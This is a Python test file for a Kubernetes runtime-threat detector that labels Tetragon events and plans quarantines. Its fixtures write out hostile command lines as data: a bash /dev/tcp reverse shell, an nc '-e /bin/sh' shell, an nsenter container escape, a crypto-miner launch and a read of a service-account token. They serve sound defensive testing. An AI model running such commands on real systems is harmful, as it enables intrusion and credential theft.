"""Runtime sensor (kavach/detectors/runtime.py): Tetragon process and file events -> high-precision alarms."""
from __future__ import annotations

import json

from kavach.detectors.runtime import RuntimeBatch, RuntimeSensorDetector, parse


def exec_event(binary, args="", pod="web-1", ns="shop"):
    return json.dumps({"process_exec": {"process": {"binary": binary, "arguments": args,
                                                    "pod": {"namespace": ns, "name": pod, "container": {"name": "web"}}},
                                        "parent": {"binary": "/bin/sh"}}, "node_name": "n1"})


def file_event(binary, path, pod="web-1"):
    return json.dumps({"process_kprobe": {"process": {"binary": binary, "pod": {"namespace": "shop", "name": pod}},
                                          "function_name": "security_file_permission",
                                          "args": [{"file_arg": {"path": path}}, {"int_arg": 4}]}})


def labels(lines):
    evs = [parse(line) for line in lines]
    return sorted((s.subject.name, s.label) for s in RuntimeSensorDetector().detect(RuntimeBatch([e for e in evs if e])))


def test_escape_reverse_shell_miner_and_secret_reads_are_named():
    got = labels([exec_event("/usr/bin/nsenter", "-t 1 -m -u -i -n sh"),
                  exec_event("/bin/bash", "-c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1", pod="api-1"),
                  exec_event("/tmp/xmrig", "-o stratum+tcp://pool.example:3333", pod="batch-1"),
                  file_event("/bin/cat", "/var/run/secrets/kubernetes.io/serviceaccount/token", pod="cart-1")])
    assert got == [("api-1", "ReverseShell"), ("batch-1", "CryptoMiner"), ("cart-1", "SensitiveFileRead"),
                   ("web-1", "EscapeAttempt")]


def test_normal_processes_and_events_without_a_pod_are_quiet():
    assert labels([exec_event("/usr/sbin/nginx", "-g daemon off;"), exec_event("/bin/sh", "-c sleep 5"),
                   json.dumps({"process_exec": {"process": {"binary": "/usr/bin/nmap"}}}), "not json"]) == []


def test_a_runtime_alarm_is_diagnosed_with_full_confidence_and_planned_as_a_quarantine():
    """Found live (2026-12-09): all five live attacks were detected, but the diagnosis went through the network-attack
    branch, got confidence 0.20, and every one went to a person with no plan."""
    from kavach.adapters.local_ai import KeywordSie, RulePlanner
    from kavach.correlation import Correlator, Diagnoser
    from kavach.domain.models import Domain, Signal, Subject, SubjectKind

    sig = Signal("runtime_sensor", Domain.NETWORK, Subject(SubjectKind.POD, "web-1", "shop"), 1.0, True, "ReverseShell",
                 {"binary": "/bin/nc", "arguments": "10.0.0.1 4444 -e /bin/sh", "meaning": "a shell or a relay connected outward"})
    inc = Correlator(cluster=None).correlate([sig])[0]
    d = Diagnoser(KeywordSie()).diagnose(inc)
    assert (d.category, d.attack_type, d.confidence) == ("runtime_threat", "ReverseShell", 1.0)
    from kavach.adapters.memory import InMemoryCluster

    plans = RulePlanner(cluster=InMemoryCluster()).plan(inc, d, ["isolate_pod", "rollout_restart"])
    assert [p.remedy for p in plans] == ["isolate_pod"] and plans[0].params["pod"] == "web-1"


def test_an_inference_alarm_is_planned_as_one_more_replica():
    from kavach.adapters.local_ai import KeywordSie, RulePlanner
    from kavach.correlation import Correlator, Diagnoser
    from kavach.domain.models import Domain, Signal, Subject, SubjectKind

    sig = Signal("inference_health", Domain.RESOURCE, Subject(SubjectKind.WORKLOAD, "vllm", "ai"), 1.0, True, "QueueBacklog",
                 {"workload": "vllm", "meaning": "9 requests waiting, 4 running, rising"})
    inc = Correlator(cluster=None).correlate([sig])[0]
    d = Diagnoser(KeywordSie()).diagnose(inc)
    assert d.confidence == 1.0
    from kavach.adapters.memory import InMemoryCluster

    assert [p.remedy for p in RulePlanner(cluster=InMemoryCluster()).plan(inc, d, ["scale_deployment"])] == ["scale_deployment"]


def test_rules_on_recorded_tetragon_events_from_a_live_cluster():
    """Real Tetragon events (minikube, 2026-12-09): 10 minutes of normal activity (the shop's health check runs
    "nc -z" 109 times: it is not a reverse shell) and the five live attacks."""
    import json
    from pathlib import Path

    from kavach.detectors.runtime import classify, parse

    data = Path(__file__).resolve().parents[1] / "data" / "benchmarks" / "tetragon_live_20261209.jsonl"
    rows = [json.loads(line) for line in data.read_text(encoding="utf-8").splitlines()]
    for r in rows:
        ev = parse(json.dumps(r["event"]))
        assert ev is not None and classify(ev) == r["expected"], (r["expected"], ev)
